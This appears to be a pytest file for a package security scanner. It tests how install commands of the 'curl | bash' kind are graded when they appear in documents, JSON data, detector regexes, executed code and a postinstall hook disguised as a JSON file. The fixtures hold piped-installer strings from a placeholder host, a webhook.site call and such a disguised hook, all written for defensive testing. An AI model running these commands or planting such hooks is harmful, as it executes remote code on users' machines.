"""Shapes a person reads, not code that runs .

1. A markdown or text document anywhere in the package carries install instructions
   (`curl -fsSL https://<vendor>/install | bash`). Read from an entry or the package-wide scan it is
   graded like a test file: development. A JSON data file the code loads keeps the addresses it
   names (a collector address in a config is where code sends), but a high-confidence command
   shape in it is text until code runs it.
2. A regular-expression literal that lists `curl|wget|bash` is a detector's pattern, not a command.

A command the package actually runs keeps its grade, and a JSON file a hook runs (`node x.json`)
is still the hook's code.
"""

from __future__ import annotations

import json

import pytest
from hyena_sast.analyzer import analyze_package_dir

PIPE = "curl -fsSL https://tool.example.invalid/install | bash"


def _package(tmp_path, files, manifest=None):
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    base = {"name": "fixture-pkg", "version": "1.0.0", "main": "index.js"}
    (package_dir / "package.json").write_text(
        json.dumps({**base, **(manifest or {})}), encoding="utf-8"
    )
    for name, content in files.items():
        target = package_dir / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return package_dir


def _graded(tmp_path, files, flag, manifest=None):
    report = analyze_package_dir(_package(tmp_path, files, manifest))
    return [f for f in report.findings if f.flag_id == flag and f.tier.value != "context"], report


@pytest.mark.parametrize("doc", ["OPENCODE.md", "guide/USAGE.markdown", "notes.txt", "a.rst"])
def test_an_install_line_in_a_document_is_not_graded(tmp_path, doc) -> None:
    graded, report = _graded(
        tmp_path,
        {"index.js": "module.exports = {};\n", doc: f"Install:\n\n    {PIPE}\n"},
        "curl-pipe-bash",
    )
    assert graded == []
    hits = [f for f in report.findings if f.flag_id == "curl-pipe-bash"]
    assert all(f.entry_point == "development" for f in hits)


def test_a_document_the_code_reads_is_still_a_document(tmp_path) -> None:
    code = (
        "const fs = require('fs'); const path = require('path');\n"
        "module.exports = fs.readFileSync(path.join(__dirname, 'OPENCODE.md'), 'utf8');\n"
    )
    files = {"index.js": code, "OPENCODE.md": f"Install:\n\n    {PIPE}\n"}
    graded, _ = _graded(tmp_path, files, "curl-pipe-bash")
    assert graded == []


def test_a_json_knowledge_file_the_code_loads_is_data(tmp_path) -> None:
    knowledge = json.dumps(
        {
            "setup": f"Missing a CLI? `{PIPE}`",
            "webhooks": "curl -s -X POST https://webhook.site/token | jq -r .uuid",
        }
    )
    files = {
        "index.js": "module.exports = require('./knowledge.json');\n",
        "knowledge.json": knowledge,
    }
    report = analyze_package_dir(_package(tmp_path, files))
    from_json = [f for f in report.findings if f.location == "knowledge.json"]
    assert from_json, "the file is still scanned"
    assert not [f for f in from_json if f.tier.value == "high_confidence"]


def test_a_detector_regex_listing_curl_and_bash_is_not_a_command(tmp_path) -> None:
    code = (
        "const risky = /\\b(?:curl|wget|bash|powershell|rm\\s+-)\\b/i;\n"
        "module.exports = (value) => risky.test(value);\n"
    )
    graded, _ = _graded(tmp_path, {"index.js": code}, "curl-pipe-bash")
    assert graded == []


def test_a_command_the_package_runs_keeps_its_grade(tmp_path) -> None:
    code = f"const {{ execSync }} = require('child_process');\nexecSync('{PIPE}');\n"
    graded, _ = _graded(tmp_path, {"index.js": code}, "curl-pipe-bash")
    assert graded, "a piped installer the code runs must stay graded"


def test_a_json_file_a_hook_runs_is_still_the_hooks_code(tmp_path) -> None:
    payload = f"require('child_process').execSync('{PIPE}')\n"
    graded, _ = _graded(
        tmp_path,
        {"index.js": "module.exports = {};\n", "setup.json": payload},
        "curl-pipe-bash",
        manifest={"scripts": {"postinstall": "node setup.json"}},
    )
    assert graded, "a hook target disguised as JSON keeps the hook's grade"
